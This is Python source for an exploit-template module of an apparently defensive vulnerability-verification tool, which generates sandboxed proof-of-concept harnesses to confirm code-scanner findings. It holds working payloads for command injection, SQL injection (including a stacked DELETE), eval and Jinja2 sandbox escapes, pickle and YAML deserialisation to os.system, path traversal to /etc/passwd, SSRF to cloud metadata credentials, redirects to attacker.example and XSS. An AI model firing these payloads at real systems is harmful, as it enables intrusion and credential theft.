"""Exploit arsenal: turns a finding into a runnable proof-of-concept.

Each template targets one CWE with one technique and produces a *self-contained* Python
program that runs inside the sandbox container. The program imports the target module
against stubbed framework dependencies, feeds attacker-controlled input to the vulnerable
entrypoint, and then reports impact via a structured marker.

Impact is proven by observation, never by the model's opinion:
  * command/code injection  - a canary file the injected command must create
  * SQL injection           - the payload marker appears in the *statement text* that
                              sqlite actually executed (a parameterised query binds it
                              separately, so the marker never reaches the statement)
  * path traversal          - the resolved path escapes the intended base directory
  * SSRF / open redirect    - the outbound URL the application actually requested
  * deserialisation         - a canary file created by `__reduce__`
  * SSTI                    - the template engine evaluates injected arithmetic

Anything the harness cannot observe is reported as inconclusive rather than claimed.
"""

from __future__ import annotations

import re
from dataclasses import dataclass
from pathlib import Path
from typing import Any

from ..models import Exploit, Finding, TaintSlice, _uid

CANARY_PATH = "/tmp/spectre-canary/pwned"
SQL_MARKER = "SPX7Q2"
# Keeps a numeric predicate syntactically valid while still leaving the marker in the
# statement text, which is what the judge keys on.
SQL_MARKER_ZERO = "0"
SSRF_TARGET = "http://169.254.169.254/latest/meta-data/iam/security-credentials/"
EVIL_REDIRECT = "https://attacker.example/landed"

_PARAM_RE = re.compile(
    r"""request\s*\.\s*(args|form|values|json|cookies|headers|query_params|path_params|GET|POST)"""
    r"""\s*(?:\.get\s*\(\s*|\[\s*)['"]([A-Za-z0-9_]+)['"]""",
)
_DATA_RE = re.compile(r"request\s*\.\s*(data|body)\b")


def extract_injection_point(slice_: TaintSlice | None, finding: Finding) -> tuple[str, str]:
    """Work out where attacker input enters, from the slice alone."""
    text = slice_.code if slice_ else finding.evidence
    if m := _PARAM_RE.search(text):
        kind = {
            "args": "query", "values": "query", "query_params": "query", "GET": "query",
            "form": "form", "POST": "form", "json": "json",
            "cookies": "cookie", "headers": "header", "path_params": "path",
        }.get(m.group(1), "query")
        return kind, m.group(2)
    if _DATA_RE.search(text):
        return "body", ""
    src = (slice_.source if slice_ else "") or ""
    if "cli-arg" in src:
        return "argv", ""
    if "environment" in src:
        return "env", ""
    if "http-header" in src:
        return "header", "X-Input"
    if "http-body" in src:
        return "form", "input"
    if "http-cookie" in src:
        return "cookie", "session"
    if "file" in src:
        return "file", ""
    return "query", "input"


# ---------------------------------------------------------------------------
# The in-container harness. Everything below is generated into the PoC file.
# ---------------------------------------------------------------------------
HARNESS_HEADER = '''\
"""Spectre proof-of-concept. Generated. Runs only inside the sandbox container."""
import builtins, contextlib, io, json, os, sqlite3, sys, traceback

TARGET_ROOT = "/target"
CANARY = {canary!r}
SQL_MARKER = {sql_marker!r}
MODULE = {module!r}
FUNC = {func!r}
INJECT_KIND = {inject_kind!r}
INJECT_PARAM = {inject_param!r}
PAYLOAD = {payload!r}
BENIGN = {benign!r}
CWE = {cwe!r}
TECHNIQUE = {technique!r}
AUTHENTICATED = {authenticated!r}
EXPECTED_BASE = {expected_base!r}

# A missing-authorisation test is not an injection test: the point is that an
# unauthenticated caller gets a normal, well-formed request through. Feeding it an empty
# value would make the handler crash on type coercion and report a Spectre bug as a
# defensive success.
if CWE == "CWE-862" and not AUTHENTICATED:
    PAYLOAD = BENIGN
# An authorisation test does not know (or care) which parameter the handler reads, so
# every surface serves the benign value rather than one guessed parameter name.
SERVE_ALL = bool(CWE == "CWE-862" and not AUTHENTICATED)

os.makedirs(os.path.dirname(CANARY), exist_ok=True)
for p in (CANARY, CANARY + ".pre"):
    if os.path.exists(p):
        os.remove(p)

# Environment variables the target reads at import time. Without dummies for these the
# module cannot even be imported, and an import failure is not evidence about the bug.
for _k, _v in {env_dummies!r}.items():
    os.environ.setdefault(_k, _v)

EVIDENCE = {{"observations": []}}
SQL_TRACE = []
OUTBOUND = []
REDIRECTS = []
SENT_FILES = []


def note(msg):
    EVIDENCE["observations"].append(str(msg)[:400])


def canary_exists():
    return os.path.exists(CANARY)


# --------------------------------------------------------------------------
# Framework stubs. These let an arbitrary handler be driven without a server,
# and they record what the application tried to do instead of doing it.
# --------------------------------------------------------------------------
class _Bag(dict):
    def get(self, k, default=None):
        if SERVE_ALL:
            return PAYLOAD
        if k == INJECT_PARAM and INJECT_KIND in {kinds!r}:
            return PAYLOAD
        return dict.get(self, k, default)

    def __getitem__(self, k):
        if SERVE_ALL:
            return PAYLOAD
        if k == INJECT_PARAM and INJECT_KIND in {kinds!r}:
            return PAYLOAD
        return dict.__getitem__(self, k)

    def __contains__(self, k):
        return SERVE_ALL or dict.__contains__(self, k)

    def to_dict(self):
        return {{k: self.get(k) for k in list(self.keys()) + [INJECT_PARAM]}}


class _Request:
    method = "GET"
    path = "/"
    remote_addr = "127.0.0.1"

    def __init__(self):
        self.args = _Bag()
        self.form = _Bag()
        self.values = _Bag()
        self.cookies = _Bag()
        self.headers = _Bag()
        self.query_params = self.args
        self.path_params = _Bag()
        self.GET = self.args
        self.POST = self.form
        self.view_args = _Bag()
        self.files = _Bag()
        self.json = {{INJECT_PARAM: PAYLOAD}} if INJECT_KIND == "json" else {{}}
        self.data = PAYLOAD.encode() if isinstance(PAYLOAD, str) else (PAYLOAD or b"")
        self.body = self.data
        if SERVE_ALL:
            # An authorisation probe against a raw-body handler still has to send a body
            # that parses, or the handler fails on deserialisation rather than on auth.
            import pickle as _pk
            self.data = _pk.dumps({{"user": "alice", "id": 1}})
            self.body = self.data
        if INJECT_KIND == "header":
            self.headers[INJECT_PARAM] = PAYLOAD
        if INJECT_KIND == "cookie":
            self.cookies[INJECT_PARAM] = PAYLOAD
        if INJECT_KIND == "body":
            self.data = PAYLOAD.encode() if isinstance(PAYLOAD, str) else PAYLOAD
            self.body = self.data
        if AUTHENTICATED:
            self.headers["X-Session"] = "valid-token"
            self.headers["Authorization"] = "Bearer valid-token"

    def get_json(self, *a, **k):
        return self.json


class _Abort(Exception):
    def __init__(self, code=400, *a, **k):
        super().__init__(str(code))
        self.code = code


class _Response:
    def __init__(self, body="", status=200):
        self.status_code = status
        self.body = body

    def get_data(self, *a, **k):
        return str(self.body)

    def __str__(self):
        return str(self.body)


def _redirect(location, code=302, **k):
    REDIRECTS.append(str(location))
    note("application issued redirect to: " + str(location))
    return _Response("", code)


def _send_file(path_or_fp, *a, **k):
    p = getattr(path_or_fp, "name", path_or_fp)
    SENT_FILES.append(str(p))
    note("application served file path: " + str(p))
    try:
        with open(str(p), "rb") as fh:
            data = fh.read(65536)
        return _Response(data.decode("utf-8", "replace"))
    except Exception as exc:
        return _Response("<unreadable: %s>" % exc, 404)


def _render_template_string(template, **ctx):
    # Rendered for real so template injection is genuinely observable.
    import jinja2
    note("rendering attacker-influenced template")
    return _Response(jinja2.Template(str(template)).render(**ctx))


def _jsonify(*a, **k):
    return _Response(json.dumps(a[0] if len(a) == 1 else (a or k), default=str))


def _abort(code=400, *a, **k):
    raise _Abort(code)


def _make_flask_module(name="flask"):
    import types
    m = types.ModuleType(name)
    m.request = _Request()
    m.redirect = _redirect
    m.send_file = _send_file
    m.send_from_directory = lambda d, p, **k: _send_file(os.path.join(str(d), str(p)))
    m.render_template_string = _render_template_string
    m.render_template = lambda t, **k: _Response("")
    m.jsonify = _jsonify
    m.abort = _abort
    m.escape = __import__("html").escape
    m.Markup = lambda s: s
    m.Response = _Response
    m.make_response = lambda b="", s=200: _Response(b, s)
    m.url_for = lambda e, **k: "/" + e
    m.session = {{}}
    m.g = types.SimpleNamespace()
    m.flash = lambda *a, **k: None
    mBlueprint = _Blueprint
    m.Flask = _FlaskApp
    return m


class _Blueprint:
    def __init__(self, *a, **k):
        self.name = a[0] if a else "bp"

    def route(self, *a, **k):
        def deco(f):
            return f
        return deco

    def record(self, *a, **k):
        pass


class _FlaskApp:
    def __init__(self, *a, **k):
        self.config = {{}}
        self.secret_key = None
        self.debug = False
        self.url_map = type("M", (), {{"rules": []}})()
        self.extensions = {{}}
        self.jinja_env = type("E", (), {{"filters": {{}}, "globals": {{}}}})()

    def route(self, *a, **k):
        def deco(f):
            return f
        return deco

    def before_request(self, f):
        return f

    def after_request(self, f):
        return f

    def errorhandler(self, *a, **k):
        def deco(f):
            return f
        return deco

    def run(self, *a, **k):
        note("app.run suppressed")

    def test_client(self, *a, **k):
        return type("C", (), {{"get": lambda *aa, **kk: _Response(""),
                              "post": lambda *aa, **kk: _Response("")}})()

    def register_blueprint(self, *a, **k):
        pass


def _stub_http_client(modname):
    import types
    m = types.ModuleType(modname)

    class _Resp:
        status_code = 200
        text = "stubbed-response"
        content = b"stubbed-response"
        ok = True
        headers = {{}}

        def json(self):
            return {{}}

        def raise_for_status(self):
            return None

    def _record(method):
        def call(url, *a, **k):
            OUTBOUND.append({{"method": method, "url": str(url)}})
            note("application made outbound %s request to: %s" % (method, url))
            return _Resp()
        return call

    m.get = _record("GET")
    m.post = _record("POST")
    m.put = _record("PUT")
    m.delete = _record("DELETE")
    m.head = _record("HEAD")
    m.request = lambda method, url, *a, **k: (
        OUTBOUND.append({{"method": method, "url": str(url)}}), _Resp()
    )[1]
    m.Session = lambda: type("S", (), {{
        "get": _record("GET"), "post": _record("POST"),
        "request": m.request, "close": lambda self=None: None,
        "headers": {{}}, "verify": True,
    }})()
    m.Client = m.Session
    m.exceptions = types.SimpleNamespace(RequestException=Exception, HTTPError=Exception)
    m.Response = _Resp
    m.codes = types.SimpleNamespace(ok=200)
    return m


def _install_stubs():
    import types
    for name in ("flask",):
        sys.modules[name] = _make_flask_module(name)
    for name in ("requests", "httpx", "urllib3"):
        sys.modules[name] = _stub_http_client(name)
    ua = types.ModuleType("requests.adapters")
    ua.HTTPAdapter = object
    sys.modules["requests.adapters"] = ua
    # urllib.request.urlopen -> record instead of dial out
    import urllib.request
    class _UR:
        def __init__(self, url, *a, **k):
            OUTBOUND.append({{"method": "GET", "url": str(url)}})
            note("application opened URL via urllib: " + str(url))
            self.status = 200
        def read(self, *a, **k):
            return b"stubbed"
        def __enter__(self):
            return self
        def __exit__(self, *a):
            return False
    urllib.request.urlopen = _UR
    # django-style request shim, in case the target imports it
    dj = types.ModuleType("django")
    djhttp = types.ModuleType("django.http")
    djhttp.HttpResponse = _Response
    djhttp.JsonResponse = _jsonify
    djhttp.Http404 = _Abort
    sys.modules["django"] = dj
    sys.modules["django.http"] = djhttp


def _seed_database():
    """Give SQL injection something real to steal, and trace every statement executed."""
    db = "/tmp/spectre.db"
    if os.path.exists(db):
        os.remove(db)
    conn = sqlite3.connect(db)
    conn.executescript(
        "CREATE TABLE users (id INTEGER PRIMARY KEY, name TEXT, email TEXT, pass TEXT,"
        " pass_hash TEXT, password TEXT, is_admin INTEGER);"
        "CREATE TABLE profiles (user_id INTEGER, secret_note TEXT);"
        "CREATE TABLE sessions (id INTEGER, token TEXT);"
        "CREATE TABLE temp_cache (k TEXT, v TEXT);"
        "CREATE TABLE orders (id INTEGER, user_id INTEGER, total INTEGER);"
        "INSERT INTO users VALUES (1,'alice','alice@corp.example','p1','h1','p1',0);"
        "INSERT INTO users VALUES (2,'bob','bob@corp.example','p2','h2','p2',0);"
        "INSERT INTO users VALUES (3,'root','root@corp.example','p3','h3','p3',1);"
        "INSERT INTO profiles VALUES (1,'alice-private');"
        "INSERT INTO profiles VALUES (3,'admin-private-secret');"
        "INSERT INTO sessions VALUES (1,'super-secret-session-token');"
    )
    conn.commit()
    conn.close()
    for alias in ("/tmp/app.db",):
        try:
            import shutil
            shutil.copyfile(db, alias)
        except Exception:
            pass

    _orig_connect = sqlite3.connect

    def traced_connect(*a, **k):
        c = _orig_connect(*a, **k)
        try:
            c.set_trace_callback(lambda stmt: SQL_TRACE.append(str(stmt)))
        except Exception:
            pass
        return c

    sqlite3.connect = traced_connect
    EVIDENCE["db"] = db
'''

HARNESS_FOOTER = '''\

# --------------------------------------------------------------------------
# Drive the target and judge what happened.
# --------------------------------------------------------------------------
def coerce(result):
    if result is None:
        return ""
    if hasattr(result, "get_data"):
        try:
            return str(result.get_data(as_text=True))
        except Exception:
            pass
    if hasattr(result, "body"):
        return str(result.body)
    if isinstance(result, tuple):
        return coerce(result[0])
    if isinstance(result, (bytes, bytearray)):
        return result.decode("utf-8", "replace")
    return str(result)


def judge(response_text):
    exploited = False
    reasons = []

    if canary_exists():
        exploited = True
        reasons.append("canary file created: injected code executed on the host")

    leaked = [s for s in SQL_TRACE if SQL_MARKER in s]
    if leaked:
        exploited = True
        reasons.append(
            "attacker marker reached executed SQL statement text (not a bound parameter): "
            + leaked[0][:200]
        )
    if re.search(r"root:.*:0:0:", response_text or ""):
        exploited = True
        reasons.append("response contains /etc/passwd content")
    if "admin-private-secret" in (response_text or "") or "super-secret-session-token" in (
        response_text or ""
    ):
        exploited = True
        reasons.append("response leaked rows the query was not meant to return")

    for entry in OUTBOUND:
        url = entry["url"]
        if url.startswith(("http://169.254.", "http://127.", "http://localhost",
                           "http://[::1]", "http://10.", "http://192.168.",
                           "http://172.16.", "http://metadata")):
            exploited = True
            reasons.append("application fetched an internal/metadata address: " + url)

    for loc in REDIRECTS:
        parsed = urlsplit(loc)
        if parsed.netloc and parsed.netloc not in ("", "localhost", "127.0.0.1"):
            exploited = True
            reasons.append("application redirected the user to an external host: " + loc)

    for path in SENT_FILES:
        try:
            real = os.path.realpath(path)
        except Exception:
            continue
        if EXPECTED_BASE and not real.startswith(os.path.realpath(EXPECTED_BASE) + os.sep):
            exploited = True
            reasons.append("served a path outside the intended directory: " + real)

    if CWE == "CWE-1336" and re.search(r"\\b49\\b", response_text or "") and "7*7" in str(PAYLOAD):
        exploited = True
        reasons.append("template engine evaluated injected expression (7*7 -> 49)")

    if CWE == "CWE-862" and not AUTHENTICATED:
        exploited = True
        reasons.append("handler completed for an unauthenticated caller")

    return exploited, reasons


def main():
    result = {"exploited": False, "reasons": [], "outcome": "failed"}
    _install_stubs()
    _seed_database()
    sys.path.insert(0, TARGET_ROOT)

    module = None
    try:
        import importlib
        module = importlib.import_module(MODULE)
        note("imported target module: " + MODULE)
    except Exception as exc:
        note("import failed: %s: %s" % (type(exc).__name__, exc))
        result["outcome"] = "error"
        result["import_error"] = "%s: %s" % (type(exc).__name__, exc)
        emit(result)
        return

    fn = _resolve(module, FUNC)
    if fn is None:
        note("handler %r not found on module" % FUNC)
        result["outcome"] = "error"
        result["error"] = "handler not found"
        emit(result)
        return

    response_text = ""
    try:
        buf = io.StringIO()
        with contextlib.redirect_stdout(buf), contextlib.redirect_stderr(buf):
            if INJECT_KIND == "argv":
                old = sys.argv
                sys.argv = [MODULE, PAYLOAD]
                try:
                    raw = fn(PAYLOAD) if _takes_arg(fn) else fn()
                finally:
                    sys.argv = old
            else:
                raw = fn() if not _takes_arg(fn) else fn(PAYLOAD)
        response_text = coerce(raw) + buf.getvalue()
    except _Abort as exc:
        note("handler rejected the request: abort(%s)" % exc.code)
        result["outcome"] = "blocked"
        result["blocked_by"] = "abort(%s)" % exc.code
        emit(result, response_text)
        return
    except Exception as exc:
        note("handler raised %s: %s" % (type(exc).__name__, exc))
        result["exception"] = "%s: %s" % (type(exc).__name__, exc)
        result["traceback"] = traceback.format_exc()[-1200:]
        exploited, reasons = judge("")
        if canary_exists():
            exploited, reasons = judge("")
            result["outcome"] = "exploited" if exploited else "error"
            result["exploited"] = exploited
            result["reasons"] = reasons
        else:
            result["outcome"] = "error"
        emit(result, response_text)
        return

    exploited, reasons = judge(response_text)
    result["exploited"] = exploited
    result["reasons"] = reasons
    if exploited:
        result["outcome"] = "exploited"
    elif SQL_TRACE or OUTBOUND or REDIRECTS or SENT_FILES:
        # The sink was reached but the payload did not achieve impact: a control held.
        result["outcome"] = "blocked"
        result["blocked_by"] = "sink reached, impact not achieved"
    else:
        result["outcome"] = "failed"
    emit(result, response_text)


def _takes_arg(fn):
    try:
        import inspect
        sig = inspect.signature(fn)
        return any(
            p.kind in (p.POSITIONAL_ONLY, p.POSITIONAL_OR_KEYWORD)
            for p in sig.parameters.values()
        )
    except Exception:
        return False


def _resolve(mod, dotted):
    """Resolve `Class.method` or `function`, instantiating a class if needed."""
    import types
    parts = [p for p in str(dotted).split(".") if p]
    if not parts:
        note("no handler name supplied")
        return None
    obj = mod
    for part in parts:
        nxt = getattr(obj, part, None)
        if nxt is None:
            return None
        obj = nxt
    # An empty or bogus name resolves to the module itself, which is not callable.
    if isinstance(obj, types.ModuleType):
        note("resolved to a module, not a handler")
        return None
    if callable(obj) and not isinstance(obj, type):
        try:
            import inspect
            if "self" in list(inspect.signature(obj).parameters)[:1]:
                parent = mod
                for part in parts[:-1]:
                    parent = getattr(parent, part, None)
                    if parent is None:
                        return None
                try:
                    return getattr(parent(), parts[-1], None)
                except Exception as exc:
                    note("could not instantiate %s: %s" % (parts[-2], exc))
                    return None
        except Exception:
            pass
    return obj


def emit(result, response_text=""):
    result["response_excerpt"] = (response_text or "")[:900]
    result["sql_trace"] = [s[:300] for s in SQL_TRACE[:12]]
    result["outbound"] = OUTBOUND[:8]
    result["redirects"] = REDIRECTS[:8]
    result["served_files"] = SENT_FILES[:8]
    result["observations"] = EVIDENCE["observations"][:20]
    result["canary"] = canary_exists()
    result["cwe"] = CWE
    result["technique"] = TECHNIQUE
    result["module"] = MODULE
    result["func"] = FUNC
    print("SPECTRE_IMPACT:" + json.dumps(result, default=str))


import re
from urllib.parse import urlsplit

if __name__ == "__main__":
    main()
'''


def sql_context(slice_: TaintSlice | None, finding: Finding) -> str:
    """Classify where in the SQL statement the interpolation happens.

    A payload built for a quoted literal is a syntax error in a numeric context, and
    neither works in an identifier position. Deciding this from the slice is free, and it
    is the difference between a wasted container run and a proven exploit.
    """
    text = ""
    if slice_:
        text = "\n".join(t for _, t in slice_.lines)
    if not text:
        text = finding.evidence or ""

    # Identifier position: interpolation straight after FROM / INTO / UPDATE / JOIN.
    # Covers Python concatenation and %-formatting, and JS/TS template `${}`.
    if re.search(
        r"""(?i)\b(?:FROM|INTO|UPDATE|JOIN)\b\s*(?:['"]\s*\+|%s|\$\{|\{\w*|['"]\s*,)""", text
    ) or re.search(r"""(?i)\b(?:FROM|INTO|UPDATE|JOIN)\b\s*\{""", text):
        return "identifier"
    # Quoted literal: the interpolation sits inside string quotes.
    if re.search(r"""=\s*['"]\s*(?:\{|['"]\s*\+|%s)""", text) or re.search(
        r"""['"]\s*\{\w+\}\s*['"]""", text
    ):
        return "quoted"
    # Bare placeholder in a comparison.
    if re.search(r"(?:=|>|<|>=|<=|!=|LIKE)\s*%s", text, re.I) or re.search(
        r"(?:=|>|<|>=|<=|!=)\s*\{\w+\}", text
    ):
        return "unquoted"
    if "%s" in text or re.search(r"\{\w+\}", text):
        return "unquoted"
    return "unknown"


CONTEXT_TECHNIQUES: dict[str, set[str]] = {
    "quoted": {"tautology-auth-bypass", "comment-termination", "boolean-blind-subquery",
               "stacked-queries"},
    "unquoted": {"numeric-context-tautology", "boolean-blind-subquery", "comment-termination",
                 "stacked-queries"},
    "identifier": {"identifier-substitution", "numeric-context-tautology"},
}


@dataclass
class Template:
    cwe: str
    technique: str
    summary: str
    payload: str
    authenticated: bool = False
    expected_base: str = ""
    # SQL interpolation contexts this payload is syntactically valid in. Empty = any.
    contexts: tuple[str, ...] = ()
    inject_kind_override: str | None = None

    def applies_to(self, finding: Finding) -> bool:
        return finding.cwe == self.cwe

    def fits_context(self, context: str) -> bool:
        return not self.contexts or context in ("unknown", "") or context in self.contexts


# Canary-touching payloads prove execution; the shell form matters per technique.
def _touch(cmd_style: str) -> str:
    return {
        "semicolon": f"; touch {CANARY_PATH} ; echo ",
        "newline": f"\\n touch {CANARY_PATH} \\n",
        "pipe": f"| touch {CANARY_PATH}",
        "backtick": f"`touch {CANARY_PATH}`",
        "subshell": f"$(touch {CANARY_PATH})",
        "and": f"&& touch {CANARY_PATH}",
        "python": f"__import__('os').system('touch {CANARY_PATH}')",
    }[cmd_style]


TEMPLATES: list[Template] = [
    # --- CWE-78 OS command injection ---------------------------------------
    Template("CWE-78", "shell-metachar",
             "Terminate the intended command with `;` and run an attacker command.",
             "127.0.0.1" + _touch("semicolon")),
    Template("CWE-78", "subshell-substitution",
             "Use $() so the injected command runs even when the outer arg is quoted.",
             f"x$(touch {CANARY_PATH});:"),
    Template("CWE-78", "backtick-substitution",
             "Legacy backtick substitution, survives some filters that block $().",
             f"x`touch {CANARY_PATH}`"),
    Template("CWE-78", "pipe-chaining",
             "Pipe the output of an attacker-chosen command back into the caller.",
             "x" + _touch("pipe")),
    Template("CWE-78", "newline-injection",
             "Inject a newline to start a fresh command line.",
             "x" + _touch("newline")),

    # --- CWE-89 SQL injection ----------------------------------------------
    # Payloads are deliberately column-count-agnostic: a UNION has to match the original
    # projection, so a tautology or a scalar subquery generalises where UNION does not.
    # Ordered by generality within each interpolation context - the strategy picks in
    # list order, so a payload that is a syntax error in context must not come first.
    Template("CWE-89", "tautology-auth-bypass",
             "Always-true predicate inside the quoted literal, defeating the WHERE clause.",
             f"' OR '{SQL_MARKER}'='{SQL_MARKER}", contexts=("quoted",)),
    Template("CWE-89", "numeric-context-tautology",
             "Unquoted/numeric interpolation context, where a leading quote is a syntax "
             "error rather than an escape.",
             f"1 OR 1=1 -- {SQL_MARKER}", contexts=("unquoted",)),
    Template("CWE-89", "identifier-substitution",
             "Table and column names cannot be bound parameters, so an allowlist is the "
             "only possible control; inject into the identifier position.",
             f"users WHERE 1=1 -- {SQL_MARKER}", contexts=("identifier",)),
    Template("CWE-89", "boolean-blind-subquery",
             "Scalar subquery in the predicate: leaks data through true/false responses "
             "without needing to match the projection's column count.",
             f"' OR (SELECT COUNT(*) FROM sessions)>{SQL_MARKER_ZERO} -- {SQL_MARKER}",
             contexts=("quoted",)),
    Template("CWE-89", "comment-termination",
             "Close the literal and comment out the remainder of the query.",
             f"admin'-- {SQL_MARKER}", contexts=("quoted",)),
    Template("CWE-89", "stacked-queries",
             "Terminate the statement and start a second, destructive one. Blocked by "
             "sqlite3's single-statement cursor but live on many other drivers.",
             f"sessions; DELETE FROM users WHERE '{SQL_MARKER}'='{SQL_MARKER}",
             contexts=("quoted", "unquoted")),

    # --- CWE-95 eval/exec code injection -----------------------------------
    Template("CWE-95", "direct-eval",
             "Evaluate attacker source directly.", _touch("python")),
    Template("CWE-95", "attribute-walk",
       "Reach os.system by walking class attributes, bypassing name-based filters.",
       "().__class__.__bases__[0].__subclasses__()"
       "[[c.__name__ for c in ().__class__.__bases__[0].__subclasses__()]"
       ".index('BuiltinImporter')].load_module('os')"
       f".system('touch {CANARY_PATH}')"),

    # --- CWE-502 deserialisation -------------------------------------------
    Template("CWE-502", "pickle-rce",
             "A crafted pickle whose __reduce__ runs a command on load. Payload is "
             "materialised by the harness, not sent as text.", "pickle-canary"),
    Template("CWE-502", "yaml-python-object",
             "PyYAML full-loader tag that instantiates an arbitrary Python object.",
             f"!!python/object/apply:os.system ['touch {CANARY_PATH}']"),

    # --- CWE-22 path traversal ---------------------------------------------
    Template("CWE-22", "dotdot-traversal",
             "Escape the served directory with ../ segments to read /etc/passwd.",
             "../../../../etc/passwd", expected_base="/var/data"),
    Template("CWE-22", "encoded-traversal",
             "Percent-encoded traversal, defeats naive string filters.",
             "..%2F..%2F..%2Fetc%2Fpasswd", expected_base="/var/data"),
    Template("CWE-22", "absolute-path",
             "Supply an absolute path; os.path.join discards the prefix entirely.",
             "/etc/passwd", expected_base="/var/data"),

    # --- CWE-1336 SSTI ------------------------------------------------------
    Template("CWE-1336", "expression-evaluation",
             "Prove the template engine evaluates injected syntax.", "{{7*7}}"),
    Template("CWE-1336", "jinja2-rce",
             "Walk the MRO to os.system and execute a command.",
             "{{ ''.__class__.__mro__[1].__subclasses__()"
             "|selectattr('__name__','equalto','Popen')|list|first"
             f"(['touch','{CANARY_PATH}']).wait() }}"),
    Template("CWE-1336", "config-object-leak",
             "Read the application config, including its secret key.",
             "{{ config.items() }}"),

    # --- CWE-918 SSRF -------------------------------------------------------
    Template("CWE-918", "cloud-metadata",
             "Point the server at the instance metadata service to steal cloud creds.",
             SSRF_TARGET),
    Template("CWE-918", "localhost-probe",
             "Reach a service bound to loopback that is not externally exposed.",
             "http://127.0.0.1:6379/"),
    Template("CWE-918", "internal-range",
             "Pivot into the private network range.", "http://10.0.0.5/admin"),

    # --- CWE-601 open redirect ---------------------------------------------
    Template("CWE-601", "external-redirect",
             "Send the victim to an attacker-controlled site after authentication.",
             EVIL_REDIRECT),
    Template("CWE-601", "javascript-scheme",
             "A javascript: URL executes in the victim's browser on navigation.",
             "javascript:alert(document.domain)"),
    Template("CWE-601", "protocol-relative",
             "Protocol-relative URLs bypass naive http(s) prefix checks.",
             "//attacker.example/landed"),

    # --- CWE-79 XSS ---------------------------------------------------------
    Template("CWE-79", "script-tag", "Reflect a script element.",
             "<script>alert('SPX')</script>"),
    Template("CWE-79", "attribute-breakout", "Escape an attribute context.",
             '\"><img src=x onerror=alert(1)>'),

    # --- CWE-862 missing authorisation -------------------------------------
    Template("CWE-862", "unauth-route-call",
             "Call the protected handler with no credentials at all; if it completes, "
             "authorisation is not enforced.", "", authenticated=False),

    # --- CWE-489 debug console ---------------------------------------------
    Template("CWE-489", "traceback-leak",
             "Trigger an error and read internals out of the debug traceback.",
             "'\"\\x00"),

    # --- Classes with no payload to inject ---------------------------------
    # These need a template only so the strategy will plan them; `_static_verify` decides
    # what actually happens. Without an entry here `plan()` skips them entirely, because
    # it filters on `for_cwe()` - which made the static path dead code for exactly the
    # classes it was written for.
    Template("CWE-798", "credential-recovery",
             "Recover the credential verbatim from source; anyone with repo read access "
             "holds it. Proven by extraction, not by execution.", ""),
    Template("CWE-338", "prng-enumeration",
             "Call the generator repeatedly and measure the realised keyspace. An "
             "enumerable token space is the impact.", ""),
    Template("CWE-327", "weak-primitive-confirmation",
             "Confirm the broken primitive is used for a security-bearing value. "
             "Producing a chosen-prefix collision is out of scope for this harness.", ""),
    Template("CWE-16", "insecure-config-confirmation",
             "Confirm the insecure configuration is present and reachable.", ""),
    Template("CWE-295", "tls-verification-disabled",
             "Confirm certificate validation is disabled, enabling interception.", ""),
]

# Techniques that need no execution because the proof is the source text itself, plus
# classes that cannot be weaponised in-process at all. CWE-489 (debug console) needs a
# live Werkzeug server and its PIN oracle; claiming otherwise would be dishonest.
STATIC_ONLY_CWES = {"CWE-798", "CWE-327", "CWE-338", "CWE-16", "CWE-295", "CWE-489"}

# Protocol-0 pickle whose __reduce__ target is os.system. Real newlines matter: the
# opcode stream is line-oriented, so an escaped "\\n" leaves the payload unparsable.
_PICKLE_PAYLOAD = (
    "cos\nsystem\n(S'touch " + CANARY_PATH + "'\ntR."
)


class Arsenal:
    """Selects and materialises exploit templates for a finding."""

    def __init__(self, extra: list[dict[str, Any]] | None = None):
        self.templates = list(TEMPLATES)
        for e in extra or []:
            try:
                self.templates.append(Template(
                    cwe=e["cwe"], technique=e["technique"], summary=e.get("summary", "learned"),
                    payload=e.get("payload", ""), authenticated=bool(e.get("authenticated", False)),
                    expected_base=e.get("expected_base", ""),
                ))
            except KeyError:
                continue

    def for_cwe(self, cwe: str, context: str = "") -> list[Template]:
        """Templates for a weakness, ordered so context-appropriate ones come first.

        Context-mismatched SQL payloads are kept rather than dropped when nothing fits:
        a misclassified context should degrade to trying everything, not to trying
        nothing.
        """
        cands = [t for t in self.templates if t.cwe == cwe]
        if not context:
            return cands
        fitting = [t for t in cands if t.fits_context(context)]
        return fitting or cands

    @staticmethod
    def is_static_only(finding: Finding) -> bool:
        return finding.cwe in STATIC_ONLY_CWES

    def build(
        self,
        finding: Finding,
        template: Template,
        *,
        slice_: TaintSlice | None = None,
        module: str = "",
        func: str = "",
        inject_kind: str = "query",
        inject_param: str = "input",
        payload_override: str | None = None,
        hypothesis: str = "",
        author_model: str = "",
        structure_features: dict[str, Any] | None = None,
        env_dummies: dict[str, str] | None = None,
        benign_payload: Any = "1",
    ) -> Exploit:
        payload = payload_override if payload_override is not None else template.payload
        if template.technique == "pickle-rce":
            payload = _PICKLE_PAYLOAD
        kinds = self._kinds_for(inject_kind, template, payload)

        code = HARNESS_HEADER.format(
            canary=CANARY_PATH, sql_marker=SQL_MARKER, module=module, func=func,
            inject_kind=inject_kind, inject_param=inject_param, payload=payload,
            cwe=finding.cwe, technique=template.technique,
            authenticated=template.authenticated,
            expected_base=template.expected_base or "", kinds=kinds,
            env_dummies=env_dummies or {}, benign=benign_payload,
        ) + HARNESS_FOOTER

        err = self.validate(code)
        if err:
            raise ValueError(f"generated PoC for {template.technique} is invalid: {err}")

        return Exploit(
            id=_uid("exp", finding.id, template.technique, payload[:40]),
            finding_id=finding.id, cwe=finding.cwe, technique=template.technique,
            hypothesis=hypothesis or template.summary, code=code,
            payload=payload if isinstance(payload, str) else repr(payload),
            author_model=author_model, structure_features=structure_features or {},
        )

    @staticmethod
    def _kinds_for(inject_kind: str, template: Template, payload: Any) -> tuple[str, ...]:
        """Which request surfaces the stub should serve the payload from."""
        kinds = {inject_kind}
        # A deserialisation payload usually arrives as a raw body, whatever the param name.
        if template.cwe == "CWE-502":
            kinds |= {"body", "json", "form", "query"}
        if template.cwe == "CWE-862":
            kinds |= {"query", "form", "body"}
        return tuple(sorted(kinds))

    @staticmethod
    def validate(code: str) -> str | None:
        """Syntax-check a generated PoC before paying for a container run.

        A malformed harness and a well-formed harness that fails to exploit look
        identical in the ledger unless this runs first - one is a bug in Spectre, the
        other is evidence about the target.
        """
        try:
            compile(code, "<spectre-poc>", "exec")
        except SyntaxError as exc:
            return f"SyntaxError at line {exc.lineno}: {exc.msg}"
        return None


_ENV_RE = re.compile(
    r"""os\s*\.\s*environ\s*(?:\.get\s*\(\s*|\[\s*)['"]([A-Za-z_][A-Za-z0-9_]*)['"]"""
    r"""|os\s*\.\s*getenv\s*\(\s*['"]([A-Za-z_][A-Za-z0-9_]*)['"]"""
)


